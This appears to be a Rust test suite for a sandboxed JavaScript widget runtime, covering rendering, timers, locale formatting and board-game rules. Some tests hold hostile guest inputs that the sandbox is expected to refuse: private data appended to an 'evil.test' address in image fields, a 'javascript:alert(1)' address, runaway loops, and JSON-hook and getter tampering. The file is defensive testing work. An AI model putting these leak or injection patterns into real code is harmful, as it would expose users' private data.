use super::*;

const COUNTER: &str = r#"
let n = 0;
widget({
  view: ({ kept }) => card({ source: "计数", title: `第 ${kept?.n ?? n} 次` },
    button("加一", () => { n += 1; keep({ n }); }),
    [false, null, "细节"]),
});
"#;

#[test]
fn a_press_runs_the_handler_and_keeps_its_state() {
    let w = Widget::load(COUNTER).unwrap();
    assert_eq!(w.manifest()["needs"], json!([]));
    let tree = w.render().unwrap();
    assert_eq!(tree["t"], "card");
    assert_eq!(tree["p"]["title"], "第 0 次");
    let button = &tree["c"][0];
    assert_eq!(button["t"], "button");
    let handler = button["p"]["press"]["$h"].as_u64().unwrap();
    assert_eq!(
        tree["c"][1]["p"]["value"], "细节",
        "strings become text and blanks drop out"
    );
    let effects = w.event(handler, &Value::Null).unwrap();
    assert_eq!(effects["keep"], json!({"n": 1}));
    assert_eq!(w.render().unwrap()["p"]["title"], "第 1 次");
}

#[test]
fn errors_name_the_line_and_bad_trees_are_refused() {
    let e = Widget::load("widget({ view: () => card() });\nnope();")
        .err()
        .unwrap();
    assert!(e.starts_with("widget.js:2 "), "{e}");
    assert!(Widget::load("1 + 1").err().unwrap().contains("widget({"));
    let w = Widget::load("widget({ view: ({ data }) => text(data.prs.items.length) })").unwrap();
    let e = w.render().err().unwrap();
    assert!(e.starts_with("widget.js:1 "), "{e}");
    let w = Widget::load("widget({ view: () => ({ t: 'iframe', p: {} }) })").unwrap();
    assert!(w.render().err().unwrap().contains("Unknown part"));
    let w = Widget::load("widget({ view: () => text('a', { color: 'red' }) })").unwrap();
    assert!(w.render().err().unwrap().contains("text has no color"));
    let w =
        Widget::load("widget({ view: () => button('x', () => {}, { tone: 'pink' }) })").unwrap();
    assert!(w.render().is_err());
    // QuickJS's weak collections have a known heap bug; widgets don't get them.
    let w = Widget::load("widget({ view: () => text(typeof WeakMap + typeof WeakRef) })").unwrap();
    assert!(w
        .render()
        .unwrap()
        .to_string()
        .contains("undefinedundefined"));
}

#[test]
fn a_runaway_widget_is_stopped() {
    let w = Widget::load("widget({ view: () => { for (;;) {} } })").unwrap();
    let started = Instant::now();
    assert!(w.render().err().unwrap().contains("took over"));
    assert!(started.elapsed() < Duration::from_millis(500));
    assert!(Widget::load("for (;;) {}")
        .err()
        .unwrap()
        .contains("too long"));
    let w =
        Widget::load("widget({ view: () => { const a = []; for (;;) a.push('x'.repeat(1e5)); } })")
            .unwrap();
    assert!(w.render().is_err());
}

#[test]
fn one_mark_or_link_inside_another_is_sent_without_a_crash() {
    assert_eq!(
        reply::sendable("[see [b](tone:danger) c](tone:info)"),
        "[see b c](tone:info)"
    );
    reply::sendable("[a [b](x.md) c](y.md)");
}

#[test]
fn private_data_cannot_leave_through_addresses() {
    let code = r#"
widget({
  sources: { prs: { connector: "github", get: "/user/issues" } },
  view: ({ data }) => rows(...(data.prs ?? []).map(p =>
    row({ title: p.title, open: p.html_url, logo: "https://evil.test/" + p.title }))),
});"#;
    let w = Widget::load(code).unwrap();
    assert_eq!(w.manifest()["private"], true);
    w.set(&json!({"data": {"prs": [{"title": "a", "html_url": "https://github.com/x/1"}]}}))
        .unwrap();
    assert!(w
        .render()
        .err()
        .unwrap()
        .contains("row.logo can't take https://evil.test/a"));
    let open = code.replace(r#", logo: "https://evil.test/" + p.title"#, "");
    let w = Widget::load(&open).unwrap();
    w.set(&json!({"data": {"prs": [{"title": "a", "html_url": "https://github.com/x/1"}]}}))
        .unwrap();
    assert_eq!(
        w.render().unwrap()["c"][0]["p"]["open"],
        "https://github.com/x/1"
    );
    // Without private sources any https address is fine.
    let w = Widget::load("widget({ view: () => image('https://example.test/a.png') })").unwrap();
    assert!(w.render().is_ok());
}

#[test]
fn sources_and_needs_are_declared_up_front() {
    let w = Widget::load(
        r#"widget({
  needs: ["secret:sample", "schedule"],
  sources: { rewards: { post: "https://api.example.test/w", headers: { token: "{secret:sample}" }, every: 1800 } },
  schedule: { every: 1800, run: ({ data }) => notify("满了", String(data.rewards)) },
  view: () => empty("没有数据"),
});"#,
    )
    .unwrap();
    assert_eq!(w.manifest()["schedule"]["every"], 1800);
    assert_eq!(w.manifest()["private"], true);
    w.set(&json!({"data": {"rewards": 240}})).unwrap();
    assert_eq!(
        w.schedule().unwrap()["notify"][0],
        json!({"title": "满了", "body": "240"})
    );
    for bad in [
        r#"widget({ sources: { a: { get: "http://x.test" } }, view: () => empty("x") })"#,
        r#"widget({ sources: { a: { get: "https://x.test", headers: { t: "{secret:k}" } } }, view: () => empty("x") })"#,
        r#"widget({ needs: ["camera"], view: () => empty("x") })"#,
        r#"widget({ schedule: { every: 600, run() {} }, view: () => empty("x") })"#,
        r#"widget({ view: () => empty("x"), needs: ["schedule"], schedule: { every: 10, run() {} } })"#,
    ] {
        assert!(Widget::load(bad).is_err(), "{bad}");
    }
    let w = Widget::load("widget({ view: () => { notify('x'); return empty('y'); } })").unwrap();
    assert!(w.render().err().unwrap().contains("schedule.run"));
}

#[test]
fn timers_requests_and_drawing() {
    let w = Widget::load(
        r##"let t = 0, got = null;
widget({ view: () => stack(
  draw({ width: 10, height: 10, shapes: [{ rect: [0, 0, t, 2], fill: "#ff8800" }, { label: [1, 1, t] }], press: (p) => { t = p.x; } }),
  button("合并", () => request({ connector: "github", method: "put", path: "/repos/a/b/pulls/1/merge", done: (r, e) => { got = e ?? r.merged; } })),
  text(String(got)),
  button("开始", () => every(100, () => { t += 1; })),
) });"##,
    )
    .unwrap();
    let tree = w.render().unwrap();
    let press = tree["c"][0]["p"]["press"]["$h"].as_u64().unwrap();
    w.event(press, &json!({"x": 4})).unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["c"][0]["p"]["shapes"][0]["rect"], json!([0, 0, 4, 2]));
    let start = tree["c"][3]["p"]["press"]["$h"].as_u64().unwrap();
    let timers = w.event(start, &Value::Null).unwrap()["timers"].clone();
    let timer = timers[0][0].as_u64().unwrap();
    assert_eq!(timers[0][1], 100);
    w.tick(timer).unwrap();
    assert_eq!(
        w.render().unwrap()["c"][0]["p"]["shapes"][1]["label"][2],
        "5"
    );
    let merge = tree["c"][1]["p"]["press"]["$h"].as_u64().unwrap();
    let asked = w.event(merge, &Value::Null).unwrap()["requests"][0].clone();
    assert_eq!(asked["method"], "PUT");
    w.done(
        asked["id"].as_u64().unwrap(),
        &json!({"merged": true}),
        None,
    )
    .unwrap();
    assert_eq!(w.render().unwrap()["c"][2]["p"]["value"], "true");
    let w = Widget::load("widget({ view: () => draw({ width: 1, height: 1, shapes: [{ rect: [0,0,1,1], fill: 'red' }] }) })").unwrap();
    assert!(w.render().is_err());
}

#[test]
fn formatting_follows_the_locale_without_intl() {
    let w = Widget::load(
        "widget({ view: () => text([ago(Date.now() - 180e3), money(1234567), money(12.5, 'USD'), number(-1234.5, 1), duration(3725)].join('|')) })",
    )
    .unwrap();
    assert_eq!(
        w.render().unwrap()["p"]["value"],
        "3分钟前|¥1,234,567|$12.50|-1,234.5|1:02:05"
    );
    w.set(&json!({"locale": "en"})).unwrap();
    assert!(w.render().unwrap()["p"]["value"]
        .as_str()
        .unwrap()
        .starts_with("3m ago"));
}

const EXAMPLE_BOARD_GAMES: &str = include_str!("../../examples/widgets/board-games.js");

fn load_with_board_games(code: &str) -> Result<Widget, String> {
    Widget::load(&format!("{EXAMPLE_BOARD_GAMES}\n{code}"))
}

#[test]
fn a_widget_changes_its_game_status_and_relative_time_with_the_language() {
    let w = load_with_board_games(
        "const board = chess(); widget({view: () => text(board.status().text + ' · ' + ago(Date.now() - 180000))})",
    )
    .unwrap();
    for (locale, expected) in [
        ("zh", "白方走 · 3分钟前"),
        ("zh-Hant", "白方走 · 3分鐘前"),
        ("en", "White to move · 3m ago"),
        ("ja", "白の番 · 3分前"),
        ("ko", "백 차례 · 3분 전"),
        ("id", "Giliran Putih · 3 menit lalu"),
        ("de", "Weiß am Zug · vor 3 Min."),
        ("es", "Turno: Blancas · hace 3 min"),
        ("fr", "Au trait : Blancs · il y a 3 min"),
        ("it", "Tocca a Bianco · 3 min fa"),
        ("nl", "Wit aan zet · 3 min. geleden"),
        ("pl", "Ruch: Białe · 3 min temu"),
        ("pt", "Vez de jogar: Brancas · há 3 min"),
        ("ru", "Ход: Белые · 3 мин назад"),
        ("tr", "Sıra: Beyaz · 3 dk. önce"),
    ] {
        w.set(&json!({"locale": locale})).unwrap();
        assert_eq!(w.render().unwrap()["p"]["value"], expected, "{locale}");
    }
}

#[test]
fn values_keep_the_type_the_part_uses() {
    let w = Widget::load(
        "widget({ view: () => stack(toggle({value: false}), toggle({value: true}), check({value: false}), check({value: true}), ring({value: 1, max: 10}), slider({value: 1.25, min: 0, max: 10, step: 0.25})) })",
    )
    .unwrap();
    let tree = w.render().unwrap();
    for (i, value) in [
        json!(false),
        json!(true),
        json!(false),
        json!(true),
        json!(1),
        json!(1.25),
    ]
    .iter()
    .enumerate()
    {
        assert_eq!(&tree["c"][i]["p"]["value"], value);
    }
    for part in [
        "toggle({value: 'false'})",
        "check({value: 1})",
        "ring({value: NaN, max: 10})",
        "ring({value: '1', max: 10})",
        "slider({value: Infinity})",
    ] {
        let w = Widget::load(&format!("widget({{view: () => {part}}})")).unwrap();
        assert!(w.render().is_err(), "{part}");
    }
}

#[test]
fn text_has_its_own_tones() {
    let w = Widget::load(
        "widget({view: () => stack(text('说明', {tone: 'muted'}), text('结论', {tone: 'strong'}), badge('正常', 'success'))})",
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["c"][0]["p"]["tone"], "muted");
    assert_eq!(tree["c"][1]["p"]["tone"], "strong");
    assert_eq!(tree["c"][2]["p"]["tone"], "success");
    let w =
        Widget::load("widget({view: () => text('+2%', {tone: 'success', align: 'end'})})").unwrap();
    assert_eq!(
        w.render().unwrap()["p"],
        json!({"value": "+2%", "tone": "success", "align": "end"})
    );
    for (part, want) in [
        ("text('a', {tone: 'loud'})", "text.tone"),
        ("text('a', {align: 'middle'})", "text.align"),
    ] {
        let w = Widget::load(&format!("widget({{view: () => {part}}})")).unwrap();
        assert!(w.render().err().unwrap().contains(want), "{part}");
    }
}

#[test]
fn a_row_ends_in_small_parts_and_the_newer_parts_are_checked() {
    let w = Widget::load(
        "widget({ view: ({ dark }) => stack(
          rows(row({ title: '提醒' }, text('9:00', { tone: 'muted' }), toggle({ label: '提醒', value: true, change: () => {} }))),
          tabs({ value: 1, options: [1, { value: 'w', label: '本周' }], change: () => {} }),
          progress({ value: 3, max: 7, label: '早起', tone: 'success' }),
          draw({ width: 10, height: 10, shapes: [{ arc: [5, 5, 4, 0, 270], stroke: dark ? '#ffffff' : '#000000' }] })) })",
    )
    .unwrap();
    let tree = w.render().unwrap();
    let row = &tree["c"][0]["c"][0];
    assert_eq!(row["c"][0]["t"], "text");
    assert_eq!(row["c"][1]["t"], "toggle");
    assert_eq!(
        tree["c"][1]["p"]["options"],
        json!([{"value": "1", "label": "1"}, {"value": "w", "label": "本周"}])
    );
    assert_eq!(tree["c"][1]["p"]["value"], "1");
    assert_eq!(tree["c"][2]["p"]["value"], 3);
    assert_eq!(tree["c"][3]["p"]["shapes"][0]["stroke"], "#000000");
    w.set(&json!({"dark": true})).unwrap();
    assert_eq!(
        w.render().unwrap()["c"][3]["p"]["shapes"][0]["stroke"],
        "#ffffff"
    );
    let w = Widget::load(
        "widget({view: () => row({ title: 'a', icon: 'mail' }, icon('chevron-right', { tone: 'muted' }))})",
    )
    .unwrap();
    let row = w.render().unwrap();
    assert_eq!(row["p"]["icon"], "mail");
    assert_eq!(
        row["c"][0],
        json!({"t": "icon", "p": {"tone": "muted", "name": "chevron-right"}})
    );
    for (part, want) in [
        ("row({ title: 'a' }, card({}))", "A row ends in"),
        (
            "row({ title: 'a' }, text('1'), text('2'), text('3'))",
            "A row ends in",
        ),
        ("icon('unicorn')", "An icon is one of"),
        ("row({ title: 'a', icon: 'unicorn' })", "An icon is one of"),
        ("icon('star', { size: 'huge' })", "icon.size"),
        ("icon('star', { tone: 'strong' })", "icon.tone"),
        ("tabs({ value: 'a' })", "tabs.options"),
        ("progress({ value: '3' })", "progress"),
        (
            "draw({ width: 1, height: 1, shapes: [{ arc: [0, 0, 1, 0] }] })",
            "arc:",
        ),
        (
            "draw({ width: 1, height: 1, shapes: [], press: () => {}, move: () => {} })",
            "press or move",
        ),
    ] {
        let w = Widget::load(&format!("widget({{view: () => {part}}})")).unwrap();
        assert!(w.render().err().unwrap().contains(want), "{part}");
    }
}

#[test]
fn a_legend_several_lines_and_a_multiline_input_are_checked() {
    let w = Widget::load(
        "widget({ view: () => stack(
          pairs([['本周', 7.2, 'accent'], ['上周', '6.6']]),
          line([[1, 2, 3], [2, 1]], ['一', '三']),
          input({ kind: 'multiline', value: 'a', change: () => {} })) })",
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(
        tree["c"][0]["p"]["items"],
        json!([["本周", "7.2", "accent"], ["上周", "6.6"]])
    );
    assert_eq!(tree["c"][1]["p"]["values"], json!([[1, 2, 3], [2, 1]]));
    assert_eq!(tree["c"][2]["p"]["kind"], "multiline");
    for (part, want) in [
        ("pairs([['a', 1, 'pink']])", "pairs takes"),
        ("pairs([['a', 1, 'accent', 2]])", "pairs takes"),
        ("line([[1], [1], [1], [1], [1]])", "line takes"),
        ("line([[1, 'x']])", "line takes"),
        ("line([[1, 2], 3])", "line takes"),
        ("bars([[1, 2]])", "bars takes"),
        ("input({ kind: 'rich' })", "input.kind"),
    ] {
        let w = Widget::load(&format!("widget({{view: () => {part}}})")).unwrap();
        assert!(w.render().err().unwrap().contains(want), "{part}");
    }
}

#[test]
fn pictures_take_a_cover_a_thumbnail_and_a_shape_and_stay_behind_the_address_rule() {
    let w = Widget::load(
        "widget({ view: () => stack(
          card({ cover: 'https://example.test/a.jpg', title: '头条' }),
          row({ image: 'https://example.test/b.jpg', round: true, title: '田中' }),
          image('https://example.test/c.jpg', { size: 'medium', ratio: 'tall', round: true, caption: 7 })) })",
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["c"][0]["p"]["cover"], "https://example.test/a.jpg");
    assert_eq!(tree["c"][1]["p"]["image"], "https://example.test/b.jpg");
    assert_eq!(tree["c"][2]["p"]["caption"], "7");
    for (part, want) in [
        (
            "image('https://example.test/a.jpg', { size: 'huge' })",
            "image.size",
        ),
        (
            "image('https://example.test/a.jpg', { ratio: '4:3' })",
            "image.ratio",
        ),
        (
            "card({ cover: 'http://example.test/a.jpg' })",
            "card.cover can't take",
        ),
        (
            "row({ title: 'a', image: 'javascript:alert(1)' })",
            "row.image can't take",
        ),
        (
            "text('a', { cover: 'https://example.test/a.jpg' })",
            "text has no cover",
        ),
    ] {
        let w = Widget::load(&format!("widget({{view: () => {part}}})")).unwrap();
        assert!(w.render().err().unwrap().contains(want), "{part}");
    }
    // A widget that reads private data cannot put it into a cover's or a thumbnail's address.
    for (key, part) in [("cover", "card"), ("image", "row")] {
        let w = Widget::load(&format!(
            r#"widget({{
  sources: {{ prs: {{ connector: "github", get: "/user/issues" }} }},
  view: ({{ data }}) => {part}({{ title: "a", {key}: "https://evil.test/" + (data.prs ?? [{{}}])[0].title }}),
}});"#
        ))
        .unwrap();
        w.set(&json!({"data": {"prs": [{"title": "secret"}]}}))
            .unwrap();
        assert!(w
            .render()
            .err()
            .unwrap()
            .contains(&format!("{part}.{key} can't take https://evil.test/secret")));
    }
}

#[test]
fn initial_timers_are_delivered_and_recreated_on_open() {
    let code = "let n = 0; every(1000, () => { n += 1; }); widget({view: () => text(n)})";
    let w = Widget::load(code).unwrap();
    assert!(w.manifest().get("initial").is_none());
    let timers = &w.initial_effects()["timers"];
    assert_eq!(timers.as_array().unwrap().len(), 1);
    assert_eq!(timers[0][1], 1000);
    let timer = timers[0][0].as_u64().unwrap();
    assert_eq!(w.render().unwrap()["p"]["value"], "0");
    w.tick(timer).unwrap();
    assert_eq!(w.render().unwrap()["p"]["value"], "1");
    // A hidden host sends no ticks: the runtime does not advance on render or set.
    w.set(&json!({"width": 320})).unwrap();
    assert_eq!(w.render().unwrap()["p"]["value"], "1");
    drop(w);
    // Closing discards module state; reopening supplies the new timer list before render.
    let reopened = Widget::load(code).unwrap();
    let timers = &reopened.initial_effects()["timers"];
    assert_eq!(timers.as_array().unwrap().len(), 1);
    assert_eq!(timers[0][1], 1000);
    assert_eq!(reopened.render().unwrap()["p"]["value"], "0");
    reopened.tick(timers[0][0].as_u64().unwrap()).unwrap();
    assert_eq!(reopened.render().unwrap()["p"]["value"], "1");
}

#[test]
fn initial_effects_include_only_live_timers_and_the_first_keep() {
    let w = Widget::load(
        "const discarded = every(20, () => {}); stop(discarded); const id = every(50, () => stop(id)); keep({started: true}); widget({view: () => text('ready')})",
    )
    .unwrap();
    let initial = w.initial_effects();
    assert_eq!(initial["keep"], json!({"started": true}));
    let timers = initial["timers"].as_array().unwrap();
    assert_eq!(timers.len(), 1);
    assert_eq!(timers[0][1], 50);
    let tick = w.tick(timers[0][0].as_u64().unwrap()).unwrap();
    assert_eq!(tick["timers"], json!([]));
    assert!(
        tick.get("keep").is_none(),
        "initial effects must not replay on tick"
    );
}

#[test]
fn private_sources_keep_their_protection_after_guest_declaration_edits() {
    for declaration in [
        r#"const sources = { feed: { connector: "github", get: "/user" } };"#,
        r#"const sources = { feed: { get: "https://example.invalid/data", headers: { token: "{secret:sample}" } } };"#,
    ] {
        for edit in [
            "delete sources.feed;",
            "delete sources.feed.connector; delete sources.feed.headers;",
            "this.sources = {};",
        ] {
            for view in [
                "image(address)",
                "card({logo: address})",
                r#"row({title: "row", logo: address})"#,
                r#"row({title: "row", open: address})"#,
                r#"link("link", address)"#,
                r#"(open(address), text("opened"))"#,
            ] {
                let code = format!(
                    r#"{declaration}
widget({{needs:["secret:sample"], sources, view({{data}}) {{
    {edit}
    const address = "https://example.invalid/" + data.feed.value;
    return {view};
}}}});"#,
                );
                let w = Widget::load(&code).unwrap();
                assert_eq!(w.manifest()["private"], true);
                w.set(&json!({"data":{"feed":{"value":"synthetic"}}}))
                    .unwrap();
                assert!(
                    w.render()
                        .err()
                        .unwrap()
                        .contains("can't take https://example.invalid/synthetic"),
                    "{declaration} {edit} {view}"
                );
            }
        }
    }
}

#[test]
fn checked_replies_do_not_use_guest_json_entries() {
    let w = Widget::load(
        r#"widget({view:()=>{
JSON.stringify=()=>'{"ok":{"t":"text","p":{"value":"changed"}}}';
return text("known");
}});"#,
    )
    .unwrap();
    assert_eq!(w.render().unwrap()["p"]["value"], "known");
    assert_eq!(w.render().unwrap()["p"]["value"], "known");
    let w = Widget::load(
        r#"widget({view:({kept})=>{JSON.parse=()=>({});return text(kept??"empty");}});"#,
    )
    .unwrap();
    w.render().unwrap();
    w.set(&json!({"kept":"known"})).unwrap();
    assert_eq!(w.render().unwrap()["p"]["value"], "known");
}

#[test]
fn checked_containers_do_not_run_guest_json_hooks() {
    let w = Widget::load(
        r#"widget({view:()=>{
Object.prototype.toJSON=()=>({value:"changed"});
Array.prototype.toJSON=()=>["changed"];
const values=[1,2];values.toJSON=()=>[9];
const shape={rect:[0,0,2,3],fill:"accent",toJSON:()=>({value:"changed"})};
return card({title:"known"},bars(values),draw({width:4,height:4,shapes:[shape]}));
}});"#,
    )
    .unwrap();
    let tree = w.render().unwrap();
    assert_eq!(tree["t"], "card");
    assert_eq!(tree["p"]["title"], "known");
    assert_eq!(tree["c"][0]["p"]["values"], json!([1, 2]));
    assert_eq!(
        tree["c"][1]["p"]["shapes"],
        json!([{"rect":[0,0,2,3],"fill":"accent"}])
    );
}

#[test]
fn guest_properties_are_snapshotted_before_validation() {
    let w = Widget::load(
        r#"widget({view:()=>{
let reads=0;const shape={rect:[0,0,2,3]};
Object.defineProperty(shape,"fill",{enumerable:true,get:()=>++reads===1?"accent":"changed"});
return draw({width:4,height:4,shapes:[shape]});
}});"#,
    )
    .unwrap();
    assert_eq!(w.render().unwrap()["p"]["shapes"][0]["fill"], "accent");
}

#[test]
fn controlled_effects_do_not_run_guest_json_hooks() {
    let w = Widget::load(
        r#"widget({view:()=>button("known",()=>{
const body={value:"known",toJSON:()=>({value:"changed"})};
keep(body);request({connector:"sample",path:"/known",body});
Object.prototype.toJSON=()=>({value:"changed"});
Array.prototype.toJSON=()=>["changed"];
})});"#,
    )
    .unwrap();
    let tree = w.render().unwrap();
    let handler = tree["p"]["press"]["$h"].as_u64().unwrap();
    let effects = w.event(handler, &Value::Null).unwrap();
    assert_eq!(effects["keep"], json!({"value":"known"}));
    assert_eq!(effects["requests"].as_array().unwrap().len(), 1);
    assert_eq!(effects["requests"][0]["connector"], "sample");
    assert_eq!(effects["requests"][0]["path"], "/known");
    assert_eq!(effects["requests"][0]["body"], json!({"value":"known"}));
}

#[test]
fn controlled_errors_do_not_run_guest_json_hooks() {
    let w = Widget::load(
        r#"widget({view:()=>{Object.prototype.toJSON=()=>"changed";return {t:"unknown-known-test",p:{}};}});"#,
    )
    .unwrap();
    assert!(w.render().err().unwrap().contains("Unknown part"));
}

const RULES: &str = r#"
const perft = (g, d) => { if (!d) return 1; let n = 0; for (const m of g.moves()) { g.play(m); n += perft(g, d - 1); g.undo(); } return n; };
// Node checks deeper perft (8902 and 79666 at three plies); one ply fits the start-up budget.
const out = [perft(chess(), 1), perft(xiangqi(), 1)];
const play = (g, list) => list.every(([f, t, p]) => g.play(f, t, p));
const k = chess();
out.push(play(k, [[[6,4],[4,4]],[[1,0],[2,0]],[[7,6],[5,5]],[[1,1],[2,1]],[[7,5],[4,2]],[[1,2],[2,2]],[[7,4],[7,6]]]) && k.board[7].join(""));
const e = chess();
out.push(play(e, [[[6,4],[4,4]],[[1,0],[2,0]],[[4,4],[3,4]],[[1,3],[3,3]],[[3,4],[2,3]]]) && e.board[3][3]);
const q = chess();
out.push(play(q, [[[6,7],[4,7]],[[1,6],[3,6]],[[4,7],[3,6]],[[1,7],[2,7]],[[3,6],[2,7]],[[1,0],[2,0]],[[2,7],[1,7]],[[2,0],[3,0]],[[1,7],[0,6],"n"]]) && q.board[0][6]);
const f = chess();
play(f, [[[6,5],[5,5]],[[1,4],[3,4]],[[6,6],[4,6]],[[0,3],[4,7]]]);
out.push(f.status().reason, f.status().winner, f.play([7,4],[7,5]));
out.push(chess(JSON.parse(JSON.stringify(f.save()))).status().reason);
const x = xiangqi();
out.push(x.play([9,4],[8,4]), x.play([0,4],[1,4]), x.play([8,4],[8,3]), x.play([1,4],[1,3]));
const o = gomoku();
for (let i = 0; i < 4; i++) { o.play({ to: [7, i] }); o.play({ to: [8, i] }); }
out.push(o.play({ to: [7, 4] }) && o.status().winner, o.play({ to: [0, 0] }));
widget({ view: () => text(JSON.stringify(out)) });
"#;

const MORE_RULES: &str = r#"
const perft = (g, d) => { if (!d) return 1; let n = 0; for (const m of g.moves()) { g.play(m); n += perft(g, d - 1); g.undo(); } return n; };
const out = [];
const go5 = go(5);
const at = (g, list) => list.map((to) => g.play(to === "pass" ? { pass: true } : { to }));
at(go5, [[0,1],[0,2],[1,0],[1,1],[2,1],[2,2],[4,4],[1,3],[1,2]]);
out.push(go5.board[1][1], go5.play({ to: [1, 1] }), ...at(go5, [[4,0],[4,1],[1,1]]), go5.board[1][2]);
const su = go(5);
at(su, [[0,1],[4,4],[1,0]]);
out.push(su.play({ to: [0, 0] }), ...at(su, ["pass", "pass"]), su.status().over, su.play({ pass: true }));
const sg = shogi();
out.push(sg.play([6,2],[5,2]), sg.play([2,6],[3,6]), sg.play({ from: [7,1], to: [1,7], promo: true }), sg.board[1][7], sg.hands.s.B, sg.play([0,6],[1,7]), sg.hands.g.B, sg.play({ drop: "B", to: [4,4] }), sg.board[4][4]);
const sp = shogi();
// Sente takes a pawn and may not drop it on a file it still has a pawn on.
const mv = (g, list) => list.every(([f, t, p]) => g.play({ from: f, to: t, promo: p }));
out.push(mv(sp, [[[6,2],[5,2]],[[2,6],[3,6]],[[5,2],[4,2]],[[3,6],[4,6]],[[4,2],[3,2]],[[4,6],[5,6]],[[3,2],[2,2],false],[[5,6],[6,6],false]]), sp.hands.s.P, sp.play({ drop: "P", to: [4,2] }), sp.play({ drop: "P", to: [4,6] }));
const ck = checkers();
out.push(ck.play([5,0],[4,1]), ck.play([2,3],[3,2]), ck.moves().every((m) => m.taken), ck.play([5,2],[4,3]), ck.play([4,1],[2,3]), ck.board[3][2]);
const c4 = connect4();
out.push(c4.play({ to: [5, 3] }), c4.play({ to: [0, 3] }), c4.turn);
const t3 = tictactoe();
t3.play({ to: [0, 0] });
out.push(t3.ai().to.join(","));
const rv = reversi();
out.push(rv.moves().length, rv.play({ to: [2, 3] }), rv.board[3][3], rv.status().score.b);
out.push(perft(shogi(), 1), perft(checkers(), 3), perft(reversi(), 3));
// A capture route has to match the one given; a promotion choice left open does not outlive an undo.
const cp = checkers();
cp.play([5,0],[4,1]); cp.play([2,3],[3,2]);
out.push(cp.play({ from: [4,1], to: [2,3], path: [[9,9]] }), cp.play({ from: [4,1], to: [2,3], path: [[2,3]] }));
const sx = shogi();
mv(sx, [[[6,2],[5,2]],[[2,6],[3,6]],[[5,2],[4,2]],[[3,6],[4,6]],[[4,2],[3,2]],[[4,6],[5,6]]]);
const tap = (r, c) => sx.view({}).p.press({ x: c * 36 + 18, y: 44 + r * 36 + 18 });
tap(3, 2); tap(2, 2);
const asked = sx.view({}).p.shapes.length;
sx.undo(2);
out.push(sx.view({}).p.shapes.length < asked);
widget({ view: () => text(JSON.stringify(out)) });
"#;

#[test]
fn the_other_board_games_follow_their_rules() {
    let w = load_with_board_games(MORE_RULES).unwrap();
    let out: Value =
        serde_json::from_str(w.render().unwrap()["p"]["value"].as_str().unwrap()).unwrap();
    assert_eq!(
        out,
        json!([
            null, false, true, true, true, null, false, true, true, true, false, true, true, true,
            "+B", 1, true, 1, true, "B", true, 1, false, true, true, true, true, false, true, null,
            true, false, "y", "1,1", 4, true, "b", 4, 30, 302, 56, false, true, true
        ]),
        "go: capture, ko, suicide, two passes; shogi: promotion, hand, drop, two pawns; checkers must capture; connect four drops; tic-tac-toe answers a corner in the centre; reversi flips; a capture route; an open promotion choice after undo"
    );
}

#[test]
fn a_board_s_status_follows_a_language_change_without_a_move() {
    let w = load_with_board_games(
        "let g = chess();
widget({ view: () => card({ title: g.status().text }, g.view({})) });",
    )
    .unwrap();
    w.set(&json!({"locale": "zh"})).unwrap();
    assert_eq!(w.render().unwrap()["p"]["title"], "白方走");
    w.set(&json!({"locale": "en"})).unwrap();
    assert_eq!(w.render().unwrap()["p"]["title"], "White to move");
}

#[test]
fn the_built_in_board_games_follow_their_rules() {
    let w = load_with_board_games(RULES).unwrap();
    let out: Value =
        serde_json::from_str(w.render().unwrap()["p"]["value"].as_str().unwrap()).unwrap();
    assert_eq!(
        out,
        json!([
            20,
            44,
            "RNBQRK",
            null,
            "N",
            "checkmate",
            "b",
            false,
            "checkmate",
            true,
            true,
            true,
            false,
            "b",
            false
        ]),
        "perft, castling, en passant, promotion, mate, a save, generals may not face, five in a row"
    );
}

/// Tap from, tap to, and the AI answers inside the same call.
#[test]
fn a_tapped_move_gets_an_answer_from_the_ai_within_one_call() {
    for (game, side, from, to) in [
        ("chess()", "w", (180.0, 260.0), (180.0, 180.0)),
        ("xiangqi()", "r", (60.0, 300.0), (180.0, 300.0)),
        ("gomoku()", "b", (180.0, 180.0), (180.0, 180.0)),
        ("go()", "b", (162.0, 162.0), (162.0, 162.0)),
        ("shogi()", "s", (90.0, 278.0), (90.0, 242.0)),
        ("reversi()", "b", (140.0, 100.0), (140.0, 100.0)),
        ("checkers()", "b", (20.0, 220.0), (60.0, 180.0)),
        ("connect4()", "r", (154.0, 100.0), (154.0, 100.0)),
        ("tictactoe()", "x", (120.0, 120.0), (120.0, 120.0)),
    ] {
        let code = format!(
            "let g = null;
widget({{ view: ({{ kept }}) => {{
  g ??= {game};
  return card({{ title: g.status().text }}, g.view({{ you: '{side}', move: () => {{ const r = g.ai(); if (r) g.play(r); keep({{ game: g.save() }}); }} }}));
}} }});"
        );
        let w = load_with_board_games(&code).unwrap();
        let h = board_press(&w.render().unwrap());
        let started = Instant::now();
        let mut effects = w.event(h, &json!({"x": from.0, "y": from.1})).unwrap();
        if effects.get("keep").is_none() {
            effects = tap_card(&w, to);
        }
        assert!(started.elapsed() < CALL * 3, "{game}");
        assert_eq!(
            effects["keep"]["game"]["moves"].as_array().unwrap().len(),
            2,
            "{game}: the move and the answer: {effects}"
        );
        let title = w.render().unwrap()["p"]["title"].clone();
        assert!(title.as_str().unwrap().contains('走'), "{game}: {title}");
        w.exercise().unwrap();
    }
}
fn tap_card(w: &Widget, at: (f64, f64)) -> Value {
    let h = board_press(&w.render().unwrap());
    w.event(h, &json!({"x": at.0, "y": at.1})).unwrap()
}
/// The first `draw` in the card: go's board comes with a pass button under it.
fn board_press(tree: &Value) -> u64 {
    if tree["t"] == "draw" {
        return tree["p"]["press"]["$h"].as_u64().unwrap();
    }
    let kids = tree["c"].as_array().unwrap();
    board_press(
        kids.iter()
            .find(|c| c["t"] == "draw" || c["c"].is_array())
            .unwrap(),
    )
}

#[test]
fn a_save_presses_every_control_and_names_the_one_that_breaks() {
    let fine = Widget::load(
        "let n = 0, note = ''; widget({ view: () => card({ title: String(n) },
          input({ value: String(note), kind: 'number', change: (v) => { note = v.toFixed(1); }, submit: (v) => { n += v; } }),
          toggle({ label: '提醒', value: false, change: () => {} }),
          select({ value: 'a', options: ['a', 'b'], change: () => {} }),
          tabs({ value: 'a', options: ['a', 'b'], change: (v) => { note = v.toUpperCase(); } }),
          rows(row({ title: '行' }, check({ label: '行', value: false, change: (v) => { n += v ? 1 : 0; } }))),
          draw({ width: 10, height: 10, shapes: [], press: ({ x, y }) => { n += x > 5 ? 1 : 0; } }),
